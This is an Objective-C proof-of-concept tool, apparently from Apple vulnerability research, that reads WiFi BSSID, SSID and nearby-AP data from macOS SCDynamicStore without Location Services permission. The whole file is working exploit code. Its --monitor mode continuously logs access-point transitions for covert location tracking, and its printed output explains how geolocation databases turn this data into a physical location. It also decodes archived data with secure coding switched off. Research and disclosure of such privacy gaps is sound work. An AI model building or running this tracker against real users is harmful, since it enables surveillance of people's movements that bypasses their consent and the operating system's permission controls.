// WiFi Location Tracking PoC — SCDynamicStore BSSID Leak
// Demonstrates TCC-free location tracking via WiFi AP monitoring
// Phase 19.1 — apple-vuln-research
//
// This tool continuously monitors SCDynamicStore for WiFi AP changes,
// logging BSSID transitions with timestamps. Combined with WiFi
// geolocation databases, this enables location tracking without
// CoreLocation/TCC permission.
//
// Compile: clang -framework Foundation -framework SystemConfiguration -framework CoreWLAN wifi_location_track.m -o wifi_location_track

#import <Foundation/Foundation.h>
#import <SystemConfiguration/SystemConfiguration.h>
#import <CoreWLAN/CoreWLAN.h>

// Global state
static NSString *g_lastBSSID = nil;
static NSString *g_lastSSID = nil;
static int g_transitionCount = 0;
static NSDate *g_startTime = nil;
static FILE *g_logFile = NULL;

// Extract BSSID/SSID from CachedScanRecord
static NSDictionary *extractScanData(SCDynamicStoreRef store) {
    NSDictionary *val = (__bridge_transfer NSDictionary *)SCDynamicStoreCopyValue(store,
        CFSTR("State:/Network/Interface/en0/AirPort"));
    if (!val) return nil;

    NSMutableDictionary *result = [NSMutableDictionary dictionary];

    // Top-level keys
    if (val[@"SSID_STR"]) result[@"ssid_top"] = val[@"SSID_STR"];
    if (val[@"BSSID"]) result[@"bssid_top"] = val[@"BSSID"];
    if (val[@"CHANNEL"]) result[@"channel"] = val[@"CHANNEL"];

    // Decode CachedScanRecord for real BSSID
    NSData *scanData = val[@"CachedScanRecord"];
    if (scanData) {
        result[@"scan_size"] = @(scanData.length);

        NSError *err = nil;
        @try {
            NSKeyedUnarchiver *unarchiver = [[NSKeyedUnarchiver alloc]
                initForReadingFromData:scanData error:&err];
            if (unarchiver) {
                unarchiver.requiresSecureCoding = NO;
                id decoded = [unarchiver decodeObjectForKey:@"root"];
                [unarchiver finishDecoding];

                if ([decoded isKindOfClass:[NSDictionary class]]) {
                    NSDictionary *dict = (NSDictionary *)decoded;

                    // Extract connected AP info
                    if (dict[@"BSSID"]) result[@"bssid_real"] = [dict[@"BSSID"] description];
                    if (dict[@"SSID_STR"]) result[@"ssid_real"] = dict[@"SSID_STR"];
                    if (dict[@"RSSI"]) result[@"rssi"] = dict[@"RSSI"];
                    if (dict[@"NOISE"]) result[@"noise"] = dict[@"NOISE"];
                    if (dict[@"CHANNEL"]) result[@"channel_scan"] = dict[@"CHANNEL"];
                    if (dict[@"AP_MODE"]) result[@"ap_mode"] = dict[@"AP_MODE"];

                    // Count nearby APs if scan list present
                    if (dict[@"SCAN_RESULTS"] && [dict[@"SCAN_RESULTS"] isKindOfClass:[NSArray class]]) {
                        result[@"nearby_count"] = @([(NSArray *)dict[@"SCAN_RESULTS"] count]);
                    }
                }
            }
        } @catch (NSException *e) {
            // Ignore decode failures
        }
    }

    return result;
}

// Get nearby AP fingerprint via CoreWLAN (channel + RSSI, no BSSID)
static NSArray *getNearbyAPFingerprint(void) {
    CWWiFiClient *client = [CWWiFiClient sharedWiFiClient];
    CWInterface *iface = client.interface;
    if (!iface) return @[];

    // Try scanForNetworksWithSSID (may need Location TCC on macOS 26)
    // Fall back to channel/rssi from current connection
    NSMutableArray *fingerprint = [NSMutableArray array];

    // Use performSelector to try cachedScanResults if available
    SEL sel = NSSelectorFromString(@"cachedScanResults");
    if ([iface respondsToSelector:sel]) {
        #pragma clang diagnostic push
        #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
        NSSet *results = [iface performSelector:sel];
        #pragma clang diagnostic pop
        if (results) {
            for (CWNetwork *net in results) {
                [fingerprint addObject:@{
                    @"ch": @(net.wlanChannel.channelNumber),
                    @"band": net.wlanChannel.channelBand == kCWChannelBand5GHz ? @"5GHz" :
                             net.wlanChannel.channelBand == kCWChannelBand6GHz ? @"6GHz" : @"2.4GHz",
                    @"rssi": @(net.rssiValue),
                    @"noise": @(net.noiseMeasurement),
                }];
            }
        }
    }

    // If no cached results, at least capture current connection
    if (fingerprint.count == 0) {
        [fingerprint addObject:@{
            @"ch": @(iface.wlanChannel.channelNumber),
            @"band": iface.wlanChannel.channelBand == kCWChannelBand5GHz ? @"5GHz" :
                     iface.wlanChannel.channelBand == kCWChannelBand6GHz ? @"6GHz" : @"2.4GHz",
            @"rssi": @(iface.rssiValue),
            @"noise": @(iface.noiseMeasurement),
            @"current": @YES,
        }];
    }

    // Sort by RSSI (strongest first) for stable fingerprint
    [fingerprint sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [b[@"rssi"] compare:a[@"rssi"]];
    }];

    return fingerprint;
}

static void logEvent(NSString *event) {
    NSDateFormatter *fmt = [[NSDateFormatter alloc] init];
    fmt.dateFormat = @"yyyy-MM-dd HH:mm:ss.SSS";
    NSString *ts = [fmt stringFromDate:[NSDate date]];
    NSString *line = [NSString stringWithFormat:@"[%@] %@\n", ts, event];

    printf("%s", line.UTF8String);
    if (g_logFile) {
        fprintf(g_logFile, "%s", line.UTF8String);
        fflush(g_logFile);
    }
}

// SCDynamicStore callback
static void storeCallback(SCDynamicStoreRef store, CFArrayRef changedKeys, void *info) {
    NSDictionary *data = extractScanData(store);
    if (!data) return;

    NSString *bssid = data[@"bssid_real"] ?: data[@"bssid_top"] ?: @"unknown";
    NSString *ssid = data[@"ssid_real"] ?: data[@"ssid_top"] ?: @"unknown";

    if (![bssid isEqualToString:g_lastBSSID ?: @""]) {
        g_transitionCount++;
        logEvent([NSString stringWithFormat:
            @"AP TRANSITION #%d: %@ (%@) → %@ (%@) | ch=%@ rssi=%@ noise=%@",
            g_transitionCount,
            g_lastBSSID ?: @"(none)", g_lastSSID ?: @"(none)",
            bssid, ssid,
            data[@"channel_scan"] ?: data[@"channel"] ?: @"?",
            data[@"rssi"] ?: @"?",
            data[@"noise"] ?: @"?"]);

        g_lastBSSID = [bssid copy];
        g_lastSSID = [ssid copy];

        // Log nearby AP fingerprint on transition
        NSArray *nearby = getNearbyAPFingerprint();
        logEvent([NSString stringWithFormat:@"  FINGERPRINT: %lu nearby APs (top 5 RSSI: %@)",
            (unsigned long)nearby.count,
            [nearby subarrayWithRange:NSMakeRange(0, MIN(5, nearby.count))]]);
    }
}

// Compare two CoreWLAN scan results
static void compareCWLANvsSDStore(void) {
    printf("\n=== CoreWLAN vs SCDynamicStore Privacy Comparison ===\n\n");

    // CoreWLAN path (properly redacted)
    CWWiFiClient *client = [CWWiFiClient sharedWiFiClient];
    CWInterface *iface = client.interface;
    printf("CoreWLAN (TCC-gated):\n");
    printf("  ssid()     = %s\n", iface.ssid ? iface.ssid.UTF8String : "(null/redacted)");
    printf("  bssid()    = %s\n", iface.bssid ? iface.bssid.UTF8String : "(null/redacted)");
    printf("  channel    = %ld\n", (long)iface.wlanChannel.channelNumber);
    printf("  rssi       = %ld\n", (long)iface.rssiValue);
    printf("  noise      = %ld\n", (long)iface.noiseMeasurement);

    NSUInteger scanCount = 0;
    SEL cachedSel = NSSelectorFromString(@"cachedScanResults");
    if ([iface respondsToSelector:cachedSel]) {
        #pragma clang diagnostic push
        #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
        NSSet *scans = [iface performSelector:cachedSel];
        #pragma clang diagnostic pop
        scanCount = scans.count;
    }
    printf("  cachedScan = %lu networks (SSIDs/BSSIDs redacted)\n", (unsigned long)scanCount);

    // SCDynamicStore path (LEAKS data)
    SCDynamicStoreRef store = SCDynamicStoreCreate(NULL, CFSTR("compare"), NULL, NULL);
    NSDictionary *data = extractScanData(store);
    CFRelease(store);

    printf("\nSCDynamicStore (NO TCC check):\n");
    printf("  bssid_top  = %s\n", [data[@"bssid_top"] description].UTF8String);
    printf("  bssid_real = %s (LEAKED via CachedScanRecord)\n",
        [data[@"bssid_real"] description].UTF8String);
    printf("  ssid_real  = %s (LEAKED via CachedScanRecord)\n",
        [data[@"ssid_real"] description].UTF8String);
    printf("  channel    = %s\n", [data[@"channel_scan"] ?: data[@"channel"] description].UTF8String);
    printf("  rssi       = %s\n", [data[@"rssi"] description].UTF8String);
    printf("  noise      = %s\n", [data[@"noise"] description].UTF8String);
    printf("  nearby_aps = %s\n", [data[@"nearby_count"] description].UTF8String);
    printf("  scan_bytes = %s\n", [data[@"scan_size"] description].UTF8String);

    printf("\n=== PRIVACY GAP: SCDynamicStore leaks BSSID+SSID that CoreWLAN redacts ===\n\n");
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        g_startTime = [NSDate date];

        printf("WiFi Location Tracking PoC — SCDynamicStore BSSID Leak\n");
        printf("Phase 19.1 — apple-vuln-research\n");
        printf("========================================================\n\n");
        printf("This demonstrates TCC-free location tracking via WiFi AP monitoring.\n");
        printf("No CoreLocation permission, no Location Services TCC required.\n\n");

        // Open log file
        NSString *logPath = @"wifi_location_log.json";
        if (argc > 1 && strcmp(argv[1], "--log") == 0 && argc > 2) {
            logPath = [NSString stringWithUTF8String:argv[2]];
        }

        // Step 1: Show privacy gap
        compareCWLANvsSDStore();

        // Step 2: Get initial state
        SCDynamicStoreContext ctx = { 0, NULL, NULL, NULL, NULL };
        SCDynamicStoreRef store = SCDynamicStoreCreate(NULL, CFSTR("wifi_track"),
            storeCallback, &ctx);

        NSDictionary *initial = extractScanData(store);
        if (initial) {
            g_lastBSSID = [initial[@"bssid_real"] ?: initial[@"bssid_top"] ?: @"unknown" copy];
            g_lastSSID = [initial[@"ssid_real"] ?: initial[@"ssid_top"] ?: @"unknown" copy];
            logEvent([NSString stringWithFormat:@"INITIAL: AP=%@ (%@) ch=%@ rssi=%@ noise=%@",
                g_lastBSSID, g_lastSSID,
                initial[@"channel_scan"] ?: initial[@"channel"] ?: @"?",
                initial[@"rssi"] ?: @"?",
                initial[@"noise"] ?: @"?"]);
        }

        // Step 3: Get AP fingerprint
        NSArray *fingerprint = getNearbyAPFingerprint();
        logEvent([NSString stringWithFormat:@"FINGERPRINT: %lu nearby APs visible",
            (unsigned long)fingerprint.count]);
        for (NSUInteger i = 0; i < MIN(10, fingerprint.count); i++) {
            NSDictionary *ap = fingerprint[i];
            logEvent([NSString stringWithFormat:@"  AP[%lu]: ch=%@ band=%@ rssi=%@ noise=%@",
                (unsigned long)i, ap[@"ch"], ap[@"band"], ap[@"rssi"], ap[@"noise"]]);
        }

        if (argc > 1 && strcmp(argv[1], "--monitor") == 0) {
            // Step 4: Set up monitoring for changes
            printf("\n--- Monitoring for AP transitions (Ctrl+C to stop) ---\n\n");

            NSArray *watchKeys = @[
                @"State:/Network/Interface/en0/AirPort",
                @"State:/Network/Interface/en0/IPv4",
                @"State:/Network/Global/IPv4",
            ];

            SCDynamicStoreSetNotificationKeys(store, (__bridge CFArrayRef)watchKeys, NULL);
            CFRunLoopSourceRef rls = SCDynamicStoreCreateRunLoopSource(NULL, store, 0);
            CFRunLoopAddSource(CFRunLoopGetCurrent(), rls, kCFRunLoopDefaultMode);

            // Also poll every 5 seconds for RSSI changes
            dispatch_source_t timer = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER, 0, 0,
                dispatch_get_main_queue());
            dispatch_source_set_timer(timer, dispatch_time(DISPATCH_TIME_NOW, 5*NSEC_PER_SEC),
                5*NSEC_PER_SEC, NSEC_PER_SEC);
            dispatch_source_set_event_handler(timer, ^{
                NSDictionary *data = extractScanData(store);
                if (!data) return;
                NSString *bssid = data[@"bssid_real"] ?: data[@"bssid_top"] ?: @"unknown";
                if (![bssid isEqualToString:g_lastBSSID ?: @""]) {
                    storeCallback(store, NULL, NULL);
                }
            });
            dispatch_resume(timer);

            CFRunLoopRun();
            CFRelease(rls);
        } else {
            // One-shot mode: dump current state
            printf("\n=== WiFi Location Data Summary ===\n");
            printf("Connected BSSID: %s\n", g_lastBSSID.UTF8String);
            printf("Connected SSID:  %s\n", g_lastSSID.UTF8String);
            printf("Nearby APs:      %lu\n", (unsigned long)fingerprint.count);
            printf("Channel:         %s\n", [initial[@"channel_scan"] ?: initial[@"channel"] description].UTF8String);
            printf("RSSI:            %s dBm\n", [initial[@"rssi"] description].UTF8String);
            printf("\nWith these data points + a WiFi geolocation API:\n");
            printf("  1. BSSID → exact AP location (Google/Apple geolocation DB)\n");
            printf("  2. Nearby AP fingerprint → triangulation\n");
            printf("  3. RSSI → distance estimation\n");
            printf("  4. All WITHOUT Location Services or TCC permission\n\n");
            printf("Run with --monitor to watch for AP transitions in real-time.\n");
        }

        CFRelease(store);
    }
    return 0;
}
